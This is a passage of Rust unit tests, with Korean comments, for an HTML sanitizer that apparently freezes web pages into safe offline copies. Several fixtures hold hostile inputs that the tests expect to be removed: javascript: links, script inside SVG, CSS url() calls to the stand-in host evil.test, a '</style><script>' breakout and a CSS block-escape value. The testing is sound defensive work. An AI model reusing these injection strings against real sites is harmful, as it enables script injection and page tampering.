        let parts = [woff];
        let src = Source { fonts: &fonts, ..Source::new(html, Url::parse("http://site.test/").unwrap(), &parts) };
        let r = sanitize(&src, &Limits::default()).expect("sanitize");
        assert_eq!(r.stats.fonts_missing, ["gone", "scripted"]);
    }

    /// 스크립트가 맡는 링크(`javascript:`)는 링크 모양을 지키는 `href="#"`이 되고, 바깥 SVG 아이콘 모음(`<use href="sprite.svg#id">`)은 복사본 안의 자원 조각을 가리킨다.
    #[test]
    fn script_links_keep_their_look_and_external_sprites_point_into_the_copy() {
        let svg = part("http://site.test/dir/s.svg", "image/svg+xml", b"<svg xmlns=\"http://www.w3.org/2000/svg\"><symbol id=\"star\"><path d=\"M0 0h1v1z\"/></symbol></svg>");
        let bad = part("http://site.test/dir/b.svg", "image/svg+xml", b"<svg xmlns=\"http://www.w3.org/2000/svg\"><script>x()</script><symbol id=\"a\"/></svg>");
        let r = run_with("<a href=\"javascript:void(0)\">js</a><svg><use href=\"s.svg#star\"/><use href=\"b.svg#a\"/><use href=\"s.svg#x&quot;y\"/></svg>", &[svg, bad]);
        let d = &r.document;
        assert!(d.contains("<a href=\"#\" rel=\"noopener noreferrer\">js</a>") && !d.contains("javascript"), "{d}");
        assert!(d.contains("<use href=\"r0#star\">") && d.matches("<use>").count() == 2, "an unsafe file or fragment is dropped: {d}");
    }

    #[test]
    fn presence_only_selectors_keep_the_attribute_with_an_empty_value() {
        let r = run("<style>[data-open] p{color:red}[ data-flag ]{x:y}div[data-mode^=dark]{color:blue}[data-both]{a:b}[data-both=x]{a:c}</style>\
<div data-open=\"SECRET-session-9\" data-flag=\"user@mail.test\" data-mode=\"dark-blue\" data-both=x data-unused=SECRET-U>x</div><p data-mode=\"http://x/y\" data-open>y</p>");
        let d = &r.document;
        assert!(!d.contains("SECRET") && !d.contains("user@mail") && !d.contains("data-unused"), "{d}");
        assert!(d.contains("data-open=\"\""), "presence kept without the value: {d}");
        assert!(d.contains("data-mode=\"dark\"") && !d.contains("dark-blue"), "a prefix selector gets just the prefix it tests, not the rest of the value: {d}");
        assert!(d.contains("data-both=\"x\""), "when both kinds are used the value is kept: {d}");
        assert!(!d.contains("http://x/y"), "a value that fails the filter is not kept: {d}");
    }

    /// 값을 견주는 선택자가 있어도 실제 값은 선택자에 적힌 글과 같을 때만 남는다: `[data-api_key=""]`가 있다고 32자리 키를 저장하면 안 되고,
    /// `[data-state="open"]`은 계속 맞아야 한다. 접두사·접미사·포함 선택자는 그 글만 쓰고, 어느 것과도 맞지 않던 값은 어느 것과도 맞지 않는 값이 된다.
    #[test]
    fn selector_tested_data_values_keep_only_the_literals_the_selectors_compare_against() {
        let key = "9f86d081884c7d659a2feaa0c55ad015";
        let r = run(&format!(
            "<style>[data-api_key=\"\"]{{a:b}}[data-state=\"open\"] p{{c:d}}[data-token^=\"ab\"]{{e:f}}[data-note$=end]{{g:h}}[data-mix^=\"pre\"]{{i:j}}[data-mix*=\"mid\"]{{i:j}}[data-mix$=\"suf\"]{{i:j}}[data-lang|=en]{{k:l}}[data-cls~=hot]{{m:n}}[data-case=\"Open\" i]{{o:p}}</style>\
<div data-api_key=\"{key}\" data-state=\"open\" data-token=\"abSECRET-token-value\" data-note=\"SECRET-then-end\" data-mix=\"pre-SECRET-mid-SECRET-suf\" data-lang=\"en-SECRET\" data-cls=\"cold SECRET hot\" data-case=\"OPEN\"><p>x</p></div>\
<div data-state=\"closed\" data-api_key=\"\">y</div>"
        ));
        let d = &r.document;
        assert!(!d.contains(key) && !d.contains("SECRET"), "{d}");
        assert!(d.contains("data-state=\"open\""), "the legit value-tested attribute keeps matching: {d}");
        assert!(d.contains("data-api_key=\"\u{b7}\""), "a secret-looking name never keeps a value, and the replacement matches none of the selectors: {d}");
        assert!(d.contains("data-token=\"\"") && d.contains("data-note=\"end\"") && d.contains("data-lang=\"en\"") && d.contains("data-cls=\"hot\"") && d.contains("data-case=\"OPEN\""), "a secret name gets an empty value even when a selector tests it; a case-insensitive match keeps what equals the literal: {d}");
        assert!(d.contains("data-mix=\"premidsuf\""), "one value that keeps all three selectors matching: {d}");
        // 어느 선택자와도 맞지 않던 값은 맞지 않는 값으로 바뀐다
        assert!(d.contains("data-state=\"\"") && !d.contains("closed"), "{d}");
        // 값이 선택자의 글과 정확히 같으면(빈 값도) 그대로고, 어느 선택자와도 맞지 않는 값은 빈 글로 대신하지 못할 때 다른 맞지 않는 글이 된다
        let u = DataUse { presence: false, tests: vec![ValueTest { op: Op::Eq, lit: "".into(), ci: false }, ValueTest { op: Op::Prefix, lit: "a".into(), ci: false }], read: false };
        assert_eq!(u.value_for("", false, false).as_deref(), Some(""));
        assert_eq!(u.value_for("zzz", false, false).as_deref(), Some("\u{b7}"));
    }

    /// 스타일이 `attr()`로 읽어 화면에 쓰는 `data-` 값은 실제 값이 남는다(깃허브 탭 줄의 `content: attr(data-content)`가 굵은 글자 폭을 잡는다. 값이 비면 탭 폭이 달라져 검증에서 떨어졌다).
    /// 재료 모으기가 그 값이 실제로 그려진다고 적은 요소(`data-tr-ar`)에서만 남는다: 같은 이름의 속성이라도 규칙이 고르지 않거나 그려지지 않는 요소의 값은 남지 않는다.
    /// 그래도 읽지 않는 속성, 비밀 이름의 속성, 긴 값, 제어 문자가 든 값은 예전처럼 남지 않는다. `xattr(`처럼 다른 이름 끝의 `attr(`는 읽기로 보지 않는다.
    #[test]
    fn data_values_a_stylesheet_reads_with_attr_keep_their_text() {
        let long = "x".repeat(MAX_ATTR_READ_CHARS + 1);
        let n = "n0nce";
        let r = run_ar(
            &format!(
                "<style>.tab::after{{content:attr(data-content);visibility:hidden}}.b::before{{content:\"(\" attr( DATA-count ) \")\"}}.w{{width:attr(data-w px, 0)}}\
.s::after{{content:attr(data-token)}}.l::after{{content:attr(data-long)}}.y{{background:xattr(data-hidden)}}[data-state=open]{{a:b}}.c::after{{content:attr(data-ctl)}}</style>\
<a class=tab data-content=\"Pull requests\" data-unused=SECRET-U data-tr-ar=\"{n} data-content data-unused\">Pull requests</a><i class=b data-count=\"5\" data-tr-ar=\"{n} DATA-COUNT\"></i><div class=w data-w=\"120\" data-tr-ar=\"{n} data-w\"></div>\
<p class=s data-token=SECRET-T data-tr-ar=\"{n} data-token\"></p><p class=l data-long=\"{long}\" data-tr-ar=\"{n} data-long\"></p><p class=y data-hidden=SECRET-H data-tr-ar=\"{n} data-hidden\"></p>\
<p data-state=\"SECRET-closed\" class=c data-ctl=\"a&#10;b\" data-tr-ar=\"{n} data-ctl\">z</p>\
<span data-content=\"SECRET-elsewhere\"></span><div hidden data-w=SECRET-W></div>"
            ),
            n,
        );
        let d = &r.document;
        assert!(d.contains("data-content=\"Pull requests\"") && d.contains("data-count=\"5\"") && d.contains("data-w=\"120\""), "{d}");
        assert!(!d.contains("SECRET") && !d.contains("data-unused") && !d.contains("data-hidden") && !d.contains(&long), "{d}");
        assert!(!d.contains("data-token") && !d.contains("data-long") && !d.contains("data-ctl"), "read but not kept: the attribute is dropped as before: {d}");
        assert!(d.contains("<span></span>") && !d.contains("data-tr-ar"), "an element the reading rule does not draw keeps no value, and the mark never stays: {d}");
        assert!(d.contains("data-state=\"\""), "a value selector that does not match keeps its non-matching value: {d}");
        // 페이지가 스스로 단 표지(이번 nonce가 없거나 다르다)는 믿지 않는다: 이름만 적은 것, 다른 nonce, 이름을 nonce 자리에 둔 것, nonce가 빈 정제
        let style = "<style>.tab::after{content:attr(data-content)}</style>";
        for mark in ["data-content", "other data-content", "data-content n0nce", "n0nce0 data-content", "N0NCE data-content"] {
            let r = run_ar(&format!("{style}<a class=tab data-content=SECRET-F data-tr-ar=\"{mark}\">x</a>"), n);
            assert!(!r.document.contains("SECRET") && !r.document.contains("data-tr-ar"), "forged mark {mark:?}: {}", r.document);
        }
        let r = run_ar(&format!("{style}<a class=tab data-content=SECRET-F data-tr-ar=\" data-content\">x</a>"), "");
        assert!(!r.document.contains("SECRET"), "an empty nonce trusts no mark: {}", r.document);
        let r = run(&format!("{style}<a class=tab data-content=SECRET-F data-tr-ar=\"data-content\">x</a>"));
        assert!(!r.document.contains("SECRET"), "{}", r.document);
        let mut m = HashMap::new();
        collect_data_names("a::after{content:attr(data-a)}b{width:attr(  data-b type(<length>), 0px)}c{x:attr(title)}d{x:attr(typeof)}", &mut m);
        assert!(m["data-a"].read && m["data-b"].read && m["typeof"].read && !m.contains_key("title"), "{m:?}");
    }

    /// CSS 객체 모델로만 넣은 규칙을 가진 `<style>`(표지 `data-tr-css`)은 글 대신 동결 때 읽은 살아 있는 규칙을 쓴다. 그 글도 다른 스타일처럼 다시 쓰인다(바깥 주소·`</style>` 없음).
    /// 번호가 없거나 범위 밖이면 요소의 글을 그대로 쓴다. 표지는 복사본에 남지 않는다.
    #[test]
    fn styles_with_cssom_only_rules_use_the_live_rules() {
        let live = vec!["p.a{color:red}".to_string(), ".b{background:url(http://evil.test/x.png)}a::after{content:\"</style><script>\"}".to_string()];
        let r = run_live("<style data-tr-css=\"0\"></style><style data-tr-css=\"1\">.b{color:green}</style><style data-tr-css=\"9\">.c{color:blue}</style><style>.d{x:y}</style><p class=a>x</p>", &live, &[]);
        let css: Vec<String> = r.resources.iter().filter(|x| x.mime == "text/css").map(|x| String::from_utf8_lossy(&x.bytes).to_string()).collect();
        assert!(css.iter().any(|c| c == "p.a{color:red}"), "{css:?}");
        assert!(css.iter().any(|c| c.contains(".b{background:none}")) && !css.iter().any(|c| c.contains("evil.test") || c.contains('<') || c.contains(".b{color:green}")), "{css:?}");
        assert!(css.iter().any(|c| c == ".c{color:blue}") && css.iter().any(|c| c == ".d{x:y}"), "an unknown index keeps the text: {css:?}");
        assert!(!r.document.contains("data-tr-css"), "{}", r.document);
    }

    /// 스크립트 애니메이션의 지금 값(`data-tr-an`)은 요소의 `style` 뒤에 붙는다(`style`이 없으면 새로 단다. SVG 요소·상자로 바뀌는 요소도 같다).
    /// 값 안의 주소도 다른 스타일처럼 다시 쓰인다. 멈춤 스타일은 맨 앞 계층에 걸리고 그림자 루트마다 다시 걸린다. 멈춤 스타일은 자리 잡는 동안(`<html data-tr-settle>`)만
    /// 전환을 끄고 끝난 애니메이션을 오래전에 시작한 것으로 둔다: 표지를 거두면 복사본도 마우스를 올리면 전환·애니메이션이 돈다.
    #[test]
    fn animated_values_are_inlined_and_the_copy_keeps_animations_and_transitions_on() {
        let anim = vec!["opacity:0.5 !important;transform:matrix(1, 0, 0, 1, 10, 0) !important;".to_string(), "background-image:url(\"http://evil.test/a.png\") !important;".to_string(), "fill:rgb(255, 0, 0) !important;".to_string()];
        let r = run_live(
            "<div data-tr-an=\"0\" style=\"color:blue\">a</div><p data-tr-an=\"0\">b</p><i data-tr-an=\"1\">c</i><svg><rect data-tr-an=\"2\" width=\"2\" height=\"2\"/></svg><iframe data-tr-an=\"0\" data-tr-box=\"block|10|10\"></iframe><b data-tr-an=\"7\">d</b>\
<x-a><template shadowrootmode=open><span>e</span></template></x-a>",
            &[],
            &anim,
        );
        let d = &r.document;
        assert!(d.contains("<div style=\"color:blue;opacity:0.5 !important;transform:matrix(1, 0, 0, 1, 10, 0) !important;\">a</div>"), "{d}");
        assert!(d.contains("<p style=\"opacity:0.5 !important;transform:matrix(1, 0, 0, 1, 10, 0) !important;\">b</p>"), "{d}");
        assert!(d.contains("<i style=\"background-image:none !important;\">c</i>") && !d.contains("evil.test"), "{d}");
        assert!(d.contains("<rect style=\"fill:rgb(255, 0, 0) !important;\""), "{d}");
        assert!(d.contains("<tr-box data-tr-if style=\"opacity:0.5 !important;transform:matrix(1, 0, 0, 1, 10, 0) !important;display:block;"), "{d}");
        assert!(d.contains("<b>d</b>") && !d.contains("data-tr-an"), "an unknown index adds nothing: {d}");
        let freeze = r.resources.iter().find(|x| x.bytes == FREEZE_CSS.as_bytes()).expect("the freeze stylesheet");
        assert_eq!(d.matches(&format!("<link rel=\"stylesheet\" href=\"{}\">", freeze.id)).count(), 2, "once in the head and once per shadow root: {d}");
        assert!(d.contains(&format!("<template shadowrootmode=\"open\"><link rel=\"stylesheet\" href=\"{}\">", freeze.id)), "{d}");
        assert!(FREEZE_CSS.starts_with("@layer ") && !FREEZE_CSS.contains("animation:none"), "{FREEZE_CSS}");
        assert!(d.starts_with("<html data-tr-settle=\"\"><head>"), "the copy opens settling: {d}");
        // 멈춤 스타일의 규칙은 모두 자리 잡는 동안(`data-tr-settle`) 또는 넘겨받는 순간(`data-tr-grab`)에만 맞는다: 문서와 그림자 루트 안 두 벌
        let body = &FREEZE_CSS["@layer tr-freeze{".len()..FREEZE_CSS.len() - 1];
        for rule in body.split_inclusive('}') {
            let sel = &rule[..rule.find('{').expect(rule)];
            assert!(sel.split(',').all(|s| s.starts_with(":root[data-tr-settle] ") || s.starts_with(":host-context(html[data-tr-settle]) ") || s.starts_with(":root[data-tr-grab] ") || s.starts_with(":host-context(html[data-tr-grab]) ")), "{rule}");
        }
        assert!(FREEZE_CSS.contains(":root[data-tr-settle] *,:root[data-tr-settle] ::before,:root[data-tr-settle] ::after{transition:none!important}"), "{FREEZE_CSS}");
        assert!(FREEZE_CSS.contains(":host-context(html[data-tr-settle]) ::before,:host-context(html[data-tr-settle]) ::after{animation-delay:-1000000s!important}"), "{FREEZE_CSS}");
        assert!(!FREEZE_CSS.contains(":root[data-tr-settle] *{"), "elements are not all set as long started unless the scan was cut: {FREEZE_CSS}");
    }

    /// 시작 시각 표지(`animation-delay`·`animation-play-state`, 표지 글의 맨 앞)는 요소의 `style`에 박지 않는다: 요소에 번호(`data-tr-an`)를 남기고 자리 잡는 동안만
    /// 맞는 규칙으로 둔다(마우스를 올려 새로 붙는 다른 애니메이션까지 그 시작 시각을 받지 않게). 같은 표지에 이어진 스크립트 애니메이션의 지금 값은 `style`에 붙는다.
    /// 가상 요소도 같다. 시간이 아닌 글이 든 시작 시각은 받지 않는다.
    #[test]
    fn animation_start_times_apply_only_while_the_copy_settles() {
        let anim = vec![
            "animation-delay:-5000ms !important;".to_string(),
            "animation-delay:-1000000s,-150ms !important;animation-play-state:paused,running !important;opacity:0.4 !important;".to_string(),
            "animation-delay:url(x) !important;".to_string(),
        ];
        let r = run_live("<div data-tr-an=\"0\" style=\"color:blue\">a</div><p data-tr-an=\"1\">b</p><i data-tr-an=\"2\">c</i><u data-tr-pa=\"b:1 a:0\">d</u>", &[], &anim);
        let d = &r.document;
        assert!(d.contains("<div data-tr-an=\"0\" style=\"color:blue\">a</div>"), "{d}");
        assert!(d.contains("<p style=\"opacity:0.4 !important;\" data-tr-an=\"1\">b</p>"), "{d}");
        assert!(d.contains("<i style=\"animation-delay:none !important;\">c</i>"), "not a start time: kept as a value (address rewritten) {d}");
        let css: Vec<String> = r.resources.iter().filter(|x| x.mime == "text/css").map(|x| String::from_utf8_lossy(&x.bytes).to_string()).collect();
        let freeze = css.iter().find(|c| c.starts_with(FREEZE_CSS)).expect("the freeze stylesheet");
        let rules = &freeze[FREEZE_CSS.len()..];
        assert!(
            rules.contains(":root[data-tr-settle] [data-tr-an=\"0\"],:root[data-tr-settle][data-tr-an=\"0\"]{animation-delay:-5000ms !important;}:host-context(html[data-tr-settle]) [data-tr-an=\"0\"]{animation-delay:-5000ms !important;}"),
            "{rules}"
        );
        assert!(rules.contains(":root[data-tr-settle][data-tr-an=\"1\"]{animation-delay:-1000000s,-150ms !important;animation-play-state:paused,running !important;}"), "{rules}");
        assert!(rules.contains(":root[data-tr-settle][data-tr-pa=\"0\"]::before{animation-delay:-1000000s,-150ms !important;animation-play-state:paused,running !important;}"), "{rules}");
        assert!(rules.contains("[data-tr-pa=\"0\"]::before{opacity:0.4 !important;}") && rules.contains(":root[data-tr-settle][data-tr-pa=\"0\"]::after{animation-delay:-5000ms !important;}"), "{rules}");
        assert!(!rules.contains("url(") && !rules.contains("data-tr-an=\"2\""), "{rules}");
        assert_eq!(split_timing("animation-delay:-5ms !important;transform:x;"), ("animation-delay:-5ms !important;".to_string(), "transform:x;"));
        assert_eq!(split_timing("opacity:1;animation-delay:-5ms;"), (String::new(), "opacity:1;animation-delay:-5ms;"));
    }

    /// 복사본 안에서 펼쳐도 되는 `<details>` 표지(`data-tr-dt="1"`)는 `<details>`에만, 값이 1일 때만 남는다.
    #[test]
    fn the_plain_details_mark_is_kept_only_on_details() {
        let r = run("<details data-tr-dt=\"1\"><summary>a</summary>b</details><details data-tr-dt=\"2\"><summary>c</summary></details><div data-tr-dt=\"1\">d</div>");
        let d = &r.document;
        assert!(d.contains("<details data-tr-dt=\"1\"><summary>a</summary>b</details><details><summary>c</summary></details><div>d</div>"), "{d}");
    }

    /// 재료 모으기가 끝난 애니메이션을 다 찾지 못했으면(`anim_cut`) 자리 잡는 동안 요소도 모두 오래전에 시작한 것으로 둔다(값을 쥐지 않고 끝난 등장 애니메이션이
    /// 복사본에서 다시 돌지 않게). 자리를 잡은 뒤에는 걸리지 않는다(마우스를 올려야 보이는 메뉴의 등장 애니메이션은 돈다).
    #[test]
    fn a_cut_animation_scan_sets_every_element_as_long_started() {
        let src = Source { anim_cut: true, ..Source::new("<p>a</p>", Url::parse("http://site.test/").unwrap(), &[]) };
        let r = sanitize(&src, &Limits::default()).expect("sanitize");
        let css: Vec<String> = r.resources.iter().filter(|x| x.mime == "text/css").map(|x| String::from_utf8_lossy(&x.bytes).to_string()).collect();
        assert!(css.iter().any(|c| *c == format!("{FREEZE_CSS}{FREEZE_CUT_CSS}")), "{css:?}");
        assert!(FREEZE_CUT_CSS.contains("{:root[data-tr-settle] *{animation-delay:-1000000s!important}") && !FREEZE_CUT_CSS.contains("transition"));
        assert!(FREEZE_CUT_CSS.contains("}:root[data-tr-settle]{animation-delay:-1000000s!important}"), "the root element too: {FREEZE_CUT_CSS}");
    }

    /// 시작 시각 표지는 어디에 있든 걸린다(2차 검수):
    /// - 인라인 SVG 요소(도는 아이콘): SVG 요소의 `data-*`는 버리지만 애니메이션 표지는 남긴다(남기지 않으면 시작 시각 규칙이 고를 것이 없다).
    /// - `<html>` 자신: 문서 쪽 규칙이 뿌리 요소도 고른다.
    /// - 페이지가 `style`에 `animation … !important`를 적은 요소: 인라인 `!important`는 맨 앞 계층의 규칙도 이기므로 시작 시각을 `style` 끝에 덧붙이고
    ///   원래 글을 `data-tr-st`에 둔다(자리를 잡으면 복사본 기록이 되돌린다). `!important`가 아니면(규칙이 이긴다) `style`을 건드리지 않는다. 상자로 바뀐 요소도 같다.
    #[test]
    fn start_time_pins_reach_svg_the_root_and_inline_important_animations() {
        let anim = vec!["animation-delay:-250ms !important;".to_string(), "animation-delay:-900ms !important;".to_string(), "animation-delay:-40ms !important;".to_string()];
        let r = run_live(
            "<html data-tr-an=\"1\"><body><svg data-x=\"1\"><circle data-tr-an=\"0\" r=\"2\" style=\"animation:spin 1s linear infinite !important\"/><rect data-tr-an=\"0\" width=\"2\" height=\"2\"/></svg>\
             <p data-tr-an=\"2\" style=\"color:red;animation:spin 1s infinite !important\">a</p><b data-tr-an=\"2\" style=\"animation:spin 1s infinite\">b</b>\
             <iframe data-tr-an=\"2\" data-tr-box=\"block|10|10\" style=\"animation-delay:2s!important\"></iframe></body></html>",
            &[],
            &anim,
        );
        let d = &r.document;
        assert!(d.starts_with("<html data-tr-an=\"1\" data-tr-settle=\"\">"), "{d}");
        assert!(d.contains("<rect data-tr-an=\"0\" width=\"2\" height=\"2\"></rect>") && !d.contains("data-x"), "{d}");
        assert!(
            d.contains("<circle data-tr-an=\"0\" r=\"2\" style=\"animation:spin 1s linear infinite !important;animation-delay:-250ms !important;\" data-tr-st=\"animation:spin 1s linear infinite !important\">"),
            "{d}"
        );
        assert!(d.contains("<p data-tr-an=\"2\" style=\"color:red;animation:spin 1s infinite !important;animation-delay:-40ms !important;\" data-tr-st=\"color:red;animation:spin 1s infinite !important\">a</p>"), "{d}");
        assert!(d.contains("<b data-tr-an=\"2\" style=\"animation:spin 1s infinite\">b</b>"), "not important: the rule wins, the style is left alone {d}");
        assert!(d.contains("<tr-box data-tr-an=\"2\" data-tr-if style=\"animation-delay:2s!important;display:block;box-sizing:border-box;width:10px;height:10px;animation-delay:-40ms !important;\" data-tr-st=\"animation-delay:2s!important;display:block;"), "{d}");
        let css: Vec<String> = r.resources.iter().filter(|x| x.mime == "text/css").map(|x| String::from_utf8_lossy(&x.bytes).to_string()).collect();
        let freeze = css.iter().find(|c| c.starts_with(FREEZE_CSS)).expect("the freeze stylesheet");
        assert!(freeze.contains(":root[data-tr-settle] [data-tr-an=\"0\"],:root[data-tr-settle][data-tr-an=\"0\"]{animation-delay:-250ms !important;}"), "{freeze}");
        assert!(freeze.contains(":root[data-tr-settle][data-tr-an=\"1\"]{animation-delay:-900ms !important;}"), "{freeze}");
    }

    /// 본문에 있던 스타일(`<style>`·스타일시트 `<link>`·SVG의 `<style>`)은 제자리에 남는다: 옮기면 그 자리의 형제 요소가 맞는 `:first-child`·`:nth-child()`·
    /// 형제 결합자가 달라진다(Emotion 같은 CSS-in-JS는 서버에서 그린 `<style>`을 요소 바로 앞에 둔다). 불러오는 동안 늦게 걸린 스타일이 전환을 돌리는 것은
    /// 자리 잡는 동안 전환을 끄는 것(`FREEZE_CSS`)이 막는다.
    #[test]
    fn body_stylesheets_stay_where_they_were() {
        let r = run_with("<html><head><style>.h{color:red}</style></head><body><div class=e><style>.e>p:first-child{color:red}</style><p>a</p></div><svg><style>.s{fill:red}</style><rect/></svg></body></html>", &[]);
        let d = &r.document;
        let id_of = |text: &str| r.resources.iter().find(|x| x.mime == "text/css" && String::from_utf8_lossy(&x.bytes) == text).map(|x| x.id.clone()).expect(text);
        let (e, s) = (id_of(".e>p:first-child{color:red}"), id_of(".s{fill:red}"));
        assert!(d.contains(&format!("<div class=\"e\"><link rel=\"stylesheet\" href=\"{e}\"><p>a</p></div>")), "{d}");
        // SVG의 `<style>`은 그 자리의 설명 요소 안에서 걸린다: `<svg>` 앞에 아무것도 끼지 않고 SVG 안의 자식 수도 같다
        assert!(d.contains(&format!("</div><svg xmlns=\"http://www.w3.org/2000/svg\"><desc><link rel=\"stylesheet\" href=\"{s}\"></desc><rect></rect></svg>")), "{d}");
        let empty = run("<button><svg><style></style><rect/></svg></button>").document;
        assert!(empty.contains("<button><svg xmlns=\"http://www.w3.org/2000/svg\"><desc></desc><rect></rect></svg></button>"), "{empty}");
    }

    /// 가상 요소(::before·::after)의 애니메이션 지금 값(`data-tr-pa="b:n a:m"`)은 멈춤 스타일의 같은 맨 앞 계층에 그 요소만 고르는 규칙으로 옮겨진다(새 번호).
    /// 주소는 다시 쓰이고, 블록을 열거나 닫는 글이 든 값과 모르는 번호·가상 요소는 옮기지 않는다.
    #[test]
    fn pseudo_element_animated_values_become_rules_in_the_freeze_layer() {
        let anim = vec![
            "opacity:0.25 !important;".to_string(),
            "transform:rotate(45deg) !important;background-image:url(\"http://evil.test/a.png\") !important;".to_string(),
            "color:red}body{display:none !important;".to_string(),
        ];
        let r = run_live("<i data-tr-pa=\"b:0 a:1\">a</i><b data-tr-pa=\"a:2 b:9 x:0\">b</b><u data-tr-pa=\"a:0\">c</u>", &[], &anim);
        let d = &r.document;
        assert!(d.contains("<i data-tr-pa=\"0\">a</i>") && d.contains("<b>b</b>") && d.contains("<u data-tr-pa=\"1\">c</u>"), "{d}");
        let css: Vec<String> = r.resources.iter().filter(|x| x.mime == "text/css").map(|x| String::from_utf8_lossy(&x.bytes).to_string()).collect();
        let freeze = css.iter().find(|c| c.starts_with(FREEZE_CSS)).expect("the freeze stylesheet");
        assert_eq!(
            &freeze[FREEZE_CSS.len()..],
            "@layer tr-freeze{[data-tr-pa=\"0\"]::before{opacity:0.25 !important;}[data-tr-pa=\"0\"]::after{transform:rotate(45deg) !important;background-image:none !important;}[data-tr-pa=\"1\"]::after{opacity:0.25 !important;}}"
        );
        assert!(!freeze.contains("evil.test") && !freeze.contains("display:none"), "{freeze}");
    }

    /// 시험용 조각: 오릴 수 있는 상자마다 정해진 바이트와 계획을 준다(일부만 담기는 것은 위쪽 절반).
    struct FakePatcher(usize);

    impl Patcher for FakePatcher {
        fn patch(&mut self, b: &PatchBox) -> Option<patch::Patch> {
            if !b.plain {
                return None;
            }
            self.0 += 1;
            let half = b.vy < 0.0;
            let h = if half { b.h / 2.0 } else { b.h };
            Some(patch::Patch { webp: b"RIFF\0\0\0\0WEBPVP8L".to_vec(), plan: patch::Plan { from: patch::From::View, x: b.vx, y: 0.0, w: b.w, h, ox: 0.0, oy: if half { b.h / 2.0 } else { 0.0 }, coverage: if half { 0.5 } else { 1.0 } } })
        }
    }

    fn run_patched(html: &str) -> (Sanitized, usize) {
        let mut p = FakePatcher(0);
        let src = Source::new(html, Url::parse("http://site.test/dir/page.html").unwrap(), &[]);
        let r = sanitize_with(&src, &Limits::default(), Some(&mut p)).expect("sanitize");
        (r, p.0)
    }

    /// 1x1 GIF(장면 `frames`개, 확장 블록 포함).
    fn gif(frames: usize) -> Vec<u8> {
        let mut g = b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff".to_vec();
        g.extend(b"\x21\xff\x0bNETSCAPE2.0\x03\x01\x00\x00\x00");
        for _ in 0..frames {
            g.extend(b"\x21\xf9\x04\x00\x0a\x00\x00\x00");
            g.extend(b"\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x44\x01\x00");
        }
        g.push(0x3b);
        g
    }

    /// 움직이는지는 바이트로 가린다: GIF는 그림 서술자 수, PNG는 `IDAT` 앞의 `acTL` 장면 수, WebP는 `VP8X`의 움직임 표지, AVIF는 `avis` 상표. 깨진 바이트는 움직이지 않는 것으로 본다.
    #[test]
    fn animated_images_are_told_from_their_bytes() {
        assert!(animated(&gif(2)) && !animated(&gif(1)));
        let cut = gif(2);
        assert!(!animated(&cut[..cut.len() - 20]) && !animated(&cut[..cut.len() - 3]), "a truncated GIF with one whole frame");
        let still = {
            let mut out = Vec::new();
            image::DynamicImage::ImageRgb8(image::RgbImage::new(2, 2)).write_to(&mut std::io::Cursor::new(&mut out), image::ImageFormat::Png).unwrap();
            out
        };
        // 서명(8)과 `IHDR` 덩어리(25) 뒤에 `acTL`을 끼운다
        let png_with = |actl: Option<u32>| {
            let mut p = still[..33].to_vec();
            if let Some(n) = actl {
                p.extend(8u32.to_be_bytes());
                p.extend(b"acTL");
                p.extend(n.to_be_bytes());
                p.extend(0u32.to_be_bytes());
                p.extend([0u8; 4]);
            }
            p.extend(&still[33..]);
            p
        };
        assert!(animated(&png_with(Some(2))) && !animated(&png_with(Some(1))) && !animated(&png_with(None)) && !animated(&still[..20]));
        let webp = |flags: u8| {
            let mut w = b"RIFF\0\0\0\0WEBPVP8X\x0a\0\0\0".to_vec();
            w.push(flags);
            w.extend([0u8; 9]);
            w
        };
        assert!(animated(&webp(0x02)) && animated(&webp(0x12)) && !animated(&webp(0x10)) && !animated(b"RIFF\0\0\0\0WEBPVP8L\0\0\0\0"));
        let avif = |major: &[u8], compat: &[u8]| {
            let mut a = ((16 + compat.len()) as u32).to_be_bytes().to_vec();
            a.extend(b"ftyp");
            a.extend(major);
            a.extend([0u8; 4]);
            a.extend(compat);
            a
        };
        assert!(animated(&avif(b"avis", b"")) && animated(&avif(b"avif", b"mif1avis")) && !animated(&avif(b"avif", b"mif1miaf")));
        assert!(!animated(&[0xFF, 0xD8, 0xFF, 0xE0]) && !animated(b""));
    }

    /// 기준 화면이 통째로 담은 움직이는 그림은 조각을 배경으로 단 `<img>`가 되고, 그림은 원본의 고유 크기를 가진 빈 SVG다. 요소·속성·페이지의 스타일(크기 규칙 포함)은
    /// 그대로 남아 `max-width:100%`인 그림은 창을 좁히면 살아 있던 그림처럼 줄고, 조각은 상자를 따라 늘고 준다(`100% 100%`).
    /// 원본 움직이는 그림은 담지 않는다. 움직이지 않는 그림, 일부만 담기는 그림, 자리 표지나 고유 크기가 없는 그림, 조각을 줄 쪽이 없을 때는 예전 그대로다.
    #[test]
    fn animated_images_in_the_reference_become_still_patches() {
        let parts = [
            part("http://site.test/dir/a.gif", "image/gif", &gif(2)),
            part("http://site.test/dir/s.gif", "image/gif", &gif(1)),
            part("http://site.test/dir/h.gif", "image/gif", &gif(3)),
            part("http://site.test/dir/t.gif", "image/gif", &gif(4)),
            part("http://site.test/dir/m.gif", "image/gif", &gif(5)),
        ];
        let html = "<a href=x><img id=a class=demo src=a.gif width=880 alt=demo style=\"max-width:100%;height:auto;padding:2px\" data-tr-src=\"http://site.test/dir/a.gif\" data-tr-pt=\"10|900|880|440|0|1|0\" data-tr-nat=\"880|440\"></a>\
<img id=s src=s.gif width=20 data-tr-pt=\"0|0|20|20|0|1|0\" data-tr-nat=\"20|20\"><img id=h src=h.gif data-tr-pt=\"0|-10|20|20|0|1|0\" data-tr-nat=\"20|20\"><img id=n src=h.gif>\
<img id=t src=t.gif data-tr-pt=\"0|0|20|20|0|0|0\" data-tr-nat=\"20|20\"><img id=m src=m.gif data-tr-pt=\"0|0|20|20|0|1|0\"><img id=z src=m.gif data-tr-pt=\"0|0|20|20|0|1|0\" data-tr-nat=\"0|20\">";
        let mut p = FakePatcher(0);
        let src = Source::new(html, Url::parse("http://site.test/dir/page.html").unwrap(), &parts);
        let r = sanitize_with(&src, &Limits::default(), Some(&mut p)).expect("sanitize");
        let d = &r.document;
        assert_eq!(r.stats.patched, 1, "{d}");
        assert!(
            d.contains("<img id=\"a\" class=\"demo\" width=\"880\" alt=\"demo\" style=\"max-width:100%;height:auto;padding:2px;background:url(r0) 0 0/100% 100% no-repeat border-box!important;border-color:transparent!important\" src=\"r1\">"),
            "the animated image in the reference becomes the frame seen at freeze: {d}"
        );
        let holder = r.resources.iter().find(|x| x.id == "r1").expect("holder");
